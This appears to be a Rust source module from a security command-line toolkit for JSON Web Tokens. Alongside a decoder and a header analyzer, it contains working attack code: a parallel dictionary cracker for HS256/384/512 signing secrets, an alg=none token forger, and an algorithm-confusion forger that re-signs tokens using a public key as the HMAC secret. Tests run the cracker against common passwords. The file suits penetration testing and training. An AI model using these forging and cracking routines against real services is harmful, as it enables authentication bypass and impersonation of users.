use hc_args::Subcommand;
use hc_digest::{Digest, LANES, Sha256, Sha384, Sha512};
use hc_encoding::base64::{decode_url_safe, encode_url_safe};
use hc_error::{Context, Result};
use std::fmt::Write as _;
use std::io::Read;
use std::marker::PhantomData;
use std::path::{Path, PathBuf};

use crate::hmac::ct_eq;

#[derive(Subcommand)]
pub enum JwtAction {
    #[command(about = "Decode a JWT token (without verification)")]
    Decode {
        #[arg(help = "JWT token string")]
        token: String,
    },
    #[command(about = "Analyze a JWT token for potential vulnerabilities")]
    Analyze {
        #[arg(help = "JWT token string")]
        token: String,
    },
    #[command(about = "Dictionary-attack the HMAC secret of an HS* JWT")]
    Crack {
        #[arg(help = "JWT token string")]
        token: String,
        #[arg(short, long, help = "Wordlist file (one secret per line)")]
        wordlist: PathBuf,
    },
    #[command(about = "Forge a token with alg=none (empty signature)")]
    ForgeNone {
        #[arg(
            help = "Existing JWT (payload kept) or raw JSON payload string",
            required_unless_present = "payload"
        )]
        token: Option<String>,
        #[arg(short, long, help = "Raw JSON payload (overrides token payload)")]
        payload: Option<String>,
    },
    #[command(
        about = "Algorithm-confusion forge: re-sign RS* token as HS256 using a public key file as HMAC secret"
    )]
    Confuse {
        #[arg(help = "JWT token string (header/payload source)")]
        token: String,
        #[arg(
            short,
            long,
            help = "Public key file (PEM or raw bytes used as HMAC secret)"
        )]
        key: PathBuf,
        #[arg(
            long,
            default_value = "HS256",
            help = "Symmetric algorithm to forge (HS256/HS384/HS512)"
        )]
        alg: String,
    },
}

pub fn run(action: JwtAction) -> Result<()> {
    match action {
        JwtAction::Decode { token } => {
            let parts = decode(&token)?;
            println!("Header:    {}", display_jwt_text(&parts.header));
            println!("Payload:   {}", display_jwt_text(&parts.payload));
            println!("Signature: {}", parts.signature_hex);
        }
        JwtAction::Analyze { token } => {
            let parts = decode(&token)?;
            println!("Header:    {}", display_jwt_text(&parts.header));
            println!("Payload:   {}", display_jwt_text(&parts.payload));
            println!(
                "Algorithm: {}",
                display_jwt_text(&extract_algorithm(&parts.header))
            );
            println!();
            let warnings = find_vulnerabilities(&parts.header);
            if warnings.is_empty() {
                println!("No obvious vulnerabilities detected.");
            } else {
                println!("Potential vulnerabilities:");
                for w in &warnings {
                    println!("  [!] {}", display_jwt_text(w));
                }
            }
        }
        JwtAction::Crack { token, wordlist } => match crack_hmac_secret(&token, &wordlist)? {
            Some(secret) => println!("Found secret: {secret}"),
            None => println!("Not found"),
        },
        JwtAction::ForgeNone { token, payload } => {
            let payload_json = if let Some(p) = payload {
                p
            } else if let Some(t) = token {
                decode(&t)?.payload
            } else {
                hc_error::bail!("Provide a token or --payload");
            };
            let forged = forge_none(&payload_json)?;
            println!("{forged}");
        }
        JwtAction::Confuse { token, key, alg } => {
            let key_bytes = read_jwt_bytes_with_limit(&key, MAX_JWT_KEY_BYTES)?;
            let forged = forge_alg_confusion(&token, &key_bytes, &alg)?;
            println!("{forged}");
        }
    }
    Ok(())
}

pub struct JwtParts {
    pub header: String,
    pub payload: String,
    pub signature_hex: String,
}

#[must_use]
pub fn display_jwt_text(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        match c {
            '\n' => out.push_str("\\n"),
            '\t' => out.push_str("\\t"),
            '\r' => out.push_str("\\r"),
            c if c.is_control() => {
                let _ = write!(out, "U+{:04X}", u32::from(c));
            }
            c => out.push(c),
        }
    }
    out
}

pub const MAX_JWT_LEN: usize = 64 * 1024;

pub const MAX_JWT_WORDLIST_BYTES: usize = 256 * 1024 * 1024;

pub const MAX_JWT_KEY_BYTES: usize = 1024 * 1024;

fn split_jwt(token: &str) -> Result<[&str; 3]> {
    let token = token.trim();
    if token.len() > MAX_JWT_LEN {
        hc_error::bail!(
            "JWT exceeds maximum length of {MAX_JWT_LEN} bytes to prevent Denial of Service"
        );
    }
    // splitn(4) bounds allocation even if the token is packed with dots.
    let mut parts = token.splitn(4, '.');
    match (parts.next(), parts.next(), parts.next(), parts.next()) {
        (Some(header), Some(payload), Some(signature), None) => Ok([header, payload, signature]),
        _ => hc_error::bail!("Invalid JWT format: expected 3 dot-separated parts"),
    }
}

pub fn decode(token: &str) -> Result<JwtParts> {
    let [header_b64, payload_b64, sig_b64] = split_jwt(token)?;

    let header_bytes =
        decode_url_safe(header_b64).context("Failed to decode JWT header (invalid base64url)")?;
    let header = String::from_utf8(header_bytes).context("JWT header is not valid UTF-8")?;

    let payload_bytes =
        decode_url_safe(payload_b64).context("Failed to decode JWT payload (invalid base64url)")?;
    let payload = String::from_utf8(payload_bytes).context("JWT payload is not valid UTF-8")?;

    let sig_bytes =
        decode_url_safe(sig_b64).context("Failed to decode JWT signature (invalid base64url)")?;
    let signature_hex = hc_encoding::hex::encode_bytes(&sig_bytes);

    Ok(JwtParts {
        header,
        payload,
        signature_hex,
    })
}

#[must_use]
pub fn extract_algorithm(header_json: &str) -> String {
    let v = hc_json::parse(header_json).unwrap_or(hc_json::Value::Null);
    v.get("alg")
        .and_then(|v| v.as_str())
        .unwrap_or("unknown")
        .to_string()
}

#[must_use]
pub fn find_vulnerabilities(header_json: &str) -> Vec<String> {
    let mut warnings = Vec::new();

    let Ok(v) = hc_json::parse(header_json) else {
        return vec!["Invalid JSON header - parsing failed".to_string()];
    };

    let alg = v.get("alg").and_then(|v| v.as_str()).unwrap_or("unknown");
    let alg_lower = alg.to_lowercase();

    if alg_lower == "none" {
        warnings.push("Algorithm is \"none\" - signature verification is disabled!".to_string());
    }

    if alg_lower == "hs256" || alg_lower == "hs384" || alg_lower == "hs512" {
        warnings.push(format!(
            "Symmetric algorithm ({alg}) - check for algorithm confusion attacks (RS256 -> HS256)"
        ));
    }

    if v.get("jku").is_some() {
        warnings.push(
            "\"jku\" (JWK Set URL) header present - possible SSRF or key injection".to_string(),
        );
    }

    if v.get("x5u").is_some() {
        warnings.push(
            "\"x5u\" (X.509 URL) header present - possible SSRF or key injection".to_string(),
        );
    }

    if v.get("kid").is_some() {
        warnings.push(
            "\"kid\" (Key ID) header present - check for SQL injection or path traversal"
                .to_string(),
        );
    }

    if v.get("jwk").is_some() {
        warnings.push(
            "\"jwk\" (embedded key) header present - possible key self-signing attack".to_string(),
        );
    }

    warnings
}

fn signing_input(token: &str) -> Result<String> {
    let [header, payload, _] = split_jwt(token)?;
    Ok(format!("{header}.{payload}"))
}

fn signature_bytes(token: &str) -> Result<Vec<u8>> {
    let [_, _, signature] = split_jwt(token)?;
    decode_url_safe(signature).context("Failed to decode JWT signature")
}

fn hs_mac(alg: &str, secret: &[u8], message: &[u8]) -> Result<Vec<u8>> {
    match alg {
        "HS256" => Ok(hmac_digest::<Sha256>(secret, message, 64)),
        "HS384" => Ok(hmac_digest::<Sha384>(secret, message, 128)),
        "HS512" => Ok(hmac_digest::<Sha512>(secret, message, 128)),
        other => hc_error::bail!("Unsupported or non-HMAC algorithm for crack: {other}"),
    }
}

fn prepare_hs_crack(token: &str) -> Result<(String, String, Vec<u8>)> {
    let parts = decode(token)?;
    let alg = extract_algorithm(&parts.header).to_ascii_uppercase();
    if !matches!(alg.as_str(), "HS256" | "HS384" | "HS512") {
        hc_error::bail!("Token algorithm is {alg} (need HS256/HS384/HS512 for dictionary crack)");
    }
    let msg = signing_input(token)?;
    let expected = signature_bytes(token)?;
    Ok((alg, msg, expected))
}

/// Verify an HS* JWT against a candidate secret.
pub fn verify_hs(token: &str, secret: &[u8]) -> Result<bool> {
    let parts = decode(token)?;
    let alg = extract_algorithm(&parts.header).to_ascii_uppercase();
    let msg = signing_input(token)?;
    let expected = signature_bytes(token)?;
    Ok(ct_eq(&expected, &hs_mac(&alg, secret, msg.as_bytes())?))
}

fn hmac_digest<D: Digest>(key: &[u8], message: &[u8], block_size: usize) -> Vec<u8> {
    let actual_key = if key.len() > block_size {
        D::digest(key).as_ref().to_vec()
    } else {
        key.to_vec()
    };
    let mut padded_key = vec![0u8; block_size];
    padded_key[..actual_key.len()].copy_from_slice(&actual_key);
    let ipad: Vec<u8> = padded_key.iter().map(|&k| k ^ 0x36).collect();
    let opad: Vec<u8> = padded_key.iter().map(|&k| k ^ 0x5c).collect();
    let mut inner = D::new();
    inner.update(&ipad);
    inner.update(message);
    let inner_hash = inner.finalize();
    let mut outer = D::new();
    outer.update(&opad);
    outer.update(inner_hash.as_ref());
    outer.finalize().as_ref().to_vec()
}

pub fn read_jwt_bytes_with_limit(path: &Path, max_bytes: usize) -> Result<Vec<u8>> {
    let max_bytes = max_bytes.min(MAX_JWT_WORDLIST_BYTES);
    let file = std::fs::File::open(path)
        .with_context(|| format!("Failed to open file: {}", path.display()))?;
    let mut buf = Vec::new();
    file.take((max_bytes as u64).saturating_add(1))
        .read_to_end(&mut buf)
        .with_context(|| format!("Failed to read file: {}", path.display()))?;
    if buf.len() > max_bytes {
        hc_error::bail!(
            "Input exceeds maximum size of {max_bytes} bytes to prevent Denial of Service"
        );
    }
    Ok(buf)
}

const WORDLIST_CHUNK: usize = 64 * 1024;
const SECRET_CHUNK: usize = 1024;

struct HmacCheck<'a, D> {
    expected: &'a [u8],
    inner: Vec<u8>,
    outer: Vec<u8>,
    digest: PhantomData<D>,
}

impl<'a, D: Digest> HmacCheck<'a, D> {
    fn new(msg: &[u8], expected: &'a [u8]) -> Self {
        Self {
            expected,
            inner: std::iter::repeat_n(0, D::BLOCK_SIZE)
                .chain(msg.iter().copied())
                .collect(),
            outer: vec![0; D::BLOCK_SIZE + D::OUTPUT_SIZE],
            digest: PhantomData,
        }
    }

    fn key(&mut self, secret: &[u8]) {
        let pads = (
            &mut self.inner[..D::BLOCK_SIZE],
            &mut self.outer[..D::BLOCK_SIZE],
        );
        if secret.len() > D::BLOCK_SIZE {
            fill_pads(pads, D::digest(secret).as_ref());
        } else {
            fill_pads(pads, secret);
        }
    }

    fn matches(&mut self, secret: &[u8]) -> bool {
        self.key(secret);
        let inner = D::digest(&self.inner);
        self.outer[D::BLOCK_SIZE..].copy_from_slice(inner.as_ref());
        ct_eq(self.expected, D::digest(&self.outer).as_ref())
    }
}

fn fill_pads((inner, outer): (&mut [u8], &mut [u8]), key: &[u8]) {
    for (index, (inner, outer)) in inner.iter_mut().zip(outer).enumerate() {
        let byte = key.get(index).copied().unwrap_or(0);
        *inner = byte ^ 0x36;
        *outer = byte ^ 0x5c;
    }
}

fn crack_secrets<'a>(
    alg: &str,
    msg: &[u8],
    expected: &[u8],
    secrets: impl Iterator<Item = &'a [u8]>,
) -> Option<String> {
    match alg {
        "HS256" => crack_with::<Sha256>(msg, expected, secrets),
        "HS384" => crack_with::<Sha384>(msg, expected, secrets),
        "HS512" => crack_with::<Sha512>(msg, expected, secrets),
        _ => None,
    }
}

fn crack_with<'a, D: Digest>(
    msg: &[u8],
    expected: &[u8],
    secrets: impl Iterator<Item = &'a [u8]>,
) -> Option<String> {
    let secrets = secrets
        .map(|line| line.strip_suffix(b"\r").unwrap_or(line))
        .filter(|secret| !secret.is_empty());
    if D::batched() {
        crack_lanes::<D>(msg, expected, secrets)
    } else {
        let mut check = HmacCheck::<D>::new(msg, expected);
        secrets.into_iter().find(|secret| check.matches(secret))
    }
    .map(|secret| String::from_utf8_lossy(secret).into_owned())
}

fn crack_lanes<'a, D: Digest>(
    msg: &[u8],
    expected: &[u8],
    mut secrets: impl Iterator<Item = &'a [u8]>,
) -> Option<&'a [u8]> {
    let mut checks: [HmacCheck<'_, D>; LANES] =
        std::array::from_fn(|_| HmacCheck::new(msg, expected));
    loop {
        let group: [Option<&[u8]>; LANES] = std::array::from_fn(|_| secrets.next());
        let first = group[0]?;
        for (check, secret) in checks.iter_mut().zip(group) {
            check.key(secret.unwrap_or(first));
        }
        let inner = D::digest_lanes(std::array::from_fn(|lane| checks[lane].inner.as_slice()));
        for (check, inner) in checks.iter_mut().zip(inner) {
            check.outer[D::BLOCK_SIZE..].copy_from_slice(inner.as_ref());
        }
        let outer = D::digest_lanes(std::array::from_fn(|lane| checks[lane].outer.as_slice()));
        let hit = outer
            .iter()
            .zip(group)
            .find_map(|(mac, secret)| secret.filter(|_| ct_eq(expected, mac.as_ref())));
        if hit.is_some() {
            return hit;
        }
    }
}

fn line_start(bytes: &[u8], at: usize) -> usize {
    match at.checked_sub(1) {
        Some(before) if before < bytes.len() => bytes[before..]
            .iter()
            .position(|&b| b == b'\n')
            .map_or(bytes.len(), |offset| at + offset),
        _ => at.min(bytes.len()),
    }
}

pub fn crack_hmac_secret(token: &str, wordlist: &Path) -> Result<Option<String>> {
    let (alg, msg, expected) = prepare_hs_crack(token)?;

    let bytes = read_jwt_bytes_with_limit(wordlist, MAX_JWT_WORDLIST_BYTES)?;
    Ok(hc_par::find_map_any(
        bytes.len().div_ceil(WORDLIST_CHUNK),
        |index| {
            let start = line_start(&bytes, index * WORDLIST_CHUNK);
            let end = line_start(&bytes, (index + 1) * WORDLIST_CHUNK);
            crack_secrets(
                &alg,
                msg.as_bytes(),
                &expected,
                bytes[start..end].split(|&b| b == b'\n'),
            )
        },
    ))
}

/// Forge alg=none token (header with none + given payload + empty signature).
pub fn forge_none(payload_json: &str) -> Result<String> {
    if payload_json.len() > MAX_JWT_LEN {
        hc_error::bail!(
            "JWT payload exceeds maximum length of {MAX_JWT_LEN} bytes to prevent Denial of Service"
        );
    }
    hc_json::parse(payload_json).context("Payload is not valid JSON")?;
    let header = r#"{"alg":"none","typ":"JWT"}"#;
    let h = encode_url_safe(header.as_bytes());
    let p = encode_url_safe(payload_json.as_bytes());
    // Empty signature segment (some libs accept trailing dot with empty sig)
    Ok(format!("{h}.{p}."))
}

/// Re-sign token header/payload as HS* using arbitrary key material (alg confusion).
pub fn forge_alg_confusion(token: &str, key: &[u8], alg: &str) -> Result<String> {
    let parts = decode(token)?;
    let alg_up = alg.to_ascii_uppercase();
    if !matches!(alg_up.as_str(), "HS256" | "HS384" | "HS512") {
        hc_error::bail!("Forge algorithm must be HS256, HS384, or HS512");
    }

    let mut header_val = hc_json::parse(&parts.header).context("Invalid header JSON")?;
    if !header_val.set("alg", hc_json::Value::String(alg_up.clone())) {
        hc_error::bail!("JWT header is not a JSON object");
    }
    let header_json = hc_json::to_string(&header_val);

    let h = encode_url_safe(header_json.as_bytes());
    let p = encode_url_safe(parts.payload.as_bytes());
    let signing = format!("{h}.{p}");

    let sig = hs_mac(&alg_up, key, signing.as_bytes())?;
    let s = encode_url_safe(&sig);
    Ok(format!("{h}.{p}.{s}"))
}

/// Crack against an in-memory list of secrets (for tests).
pub fn crack_hmac_secret_list(token: &str, secrets: &[&str]) -> Result<Option<String>> {
    let (alg, msg, expected) = prepare_hs_crack(token)?;
    Ok(hc_par::find_map_chunks(secrets, SECRET_CHUNK, |chunk| {
        crack_secrets(
            &alg,
            msg.as_bytes(),
            &expected,
            chunk.iter().map(|secret| secret.as_bytes()),
        )
    }))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn secrets(long: &[u8]) -> Vec<&[u8]> {
        let mut list: Vec<&[u8]> = vec![
            b"password",
            b"123456",
            b"admin",
            b"letmein",
            b"qwerty",
            b"jwt",
            b"hunter2",
            b"key",
            b"secret",
            b"changeme",
            b"root",
            b"toor",
            b"flag{hs}",
        ];
        list.push(long);
        list.extend_from_slice(&[b"tail".as_slice(), b"last"]);
        list
    }

    fn found<D: Digest>(secret: &[u8], long: &[u8]) -> Option<Vec<u8>> {
        let message = b"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJjdGYifQ";
        let expected = hmac_digest::<D>(secret, message, D::BLOCK_SIZE);
        crack_lanes::<D>(message, &expected, secrets(long).into_iter()).map(<[u8]>::to_vec)
    }

    #[test]
    fn crack_lanes_finds_a_secret_in_the_first_group() {
        let long = [0x6b; 200];
        assert_eq!(
            found::<Sha256>(b"hunter2", &long),
            Some(b"hunter2".to_vec())
        );
        assert_eq!(
            found::<Sha384>(b"hunter2", &long),
            Some(b"hunter2".to_vec())
        );
        assert_eq!(
            found::<Sha512>(b"hunter2", &long),
            Some(b"hunter2".to_vec())
        );
    }

    #[test]
    fn crack_lanes_finds_a_secret_longer_than_a_block() {
        let long = [0x6b; 200];
        assert_eq!(found::<Sha256>(&long, &long), Some(long.to_vec()));
        assert_eq!(found::<Sha512>(&long, &long), Some(long.to_vec()));
    }

    #[test]
    fn crack_lanes_finds_a_secret_in_the_last_partial_group() {
        let long = [0x6b; 200];
        assert_eq!(found::<Sha256>(b"last", &long), Some(b"last".to_vec()));
    }

    #[test]
    fn crack_lanes_finds_nothing_for_another_secret() {
        let long = [0x6b; 200];
        assert_eq!(found::<Sha256>(b"absent", &long), None);
    }
}
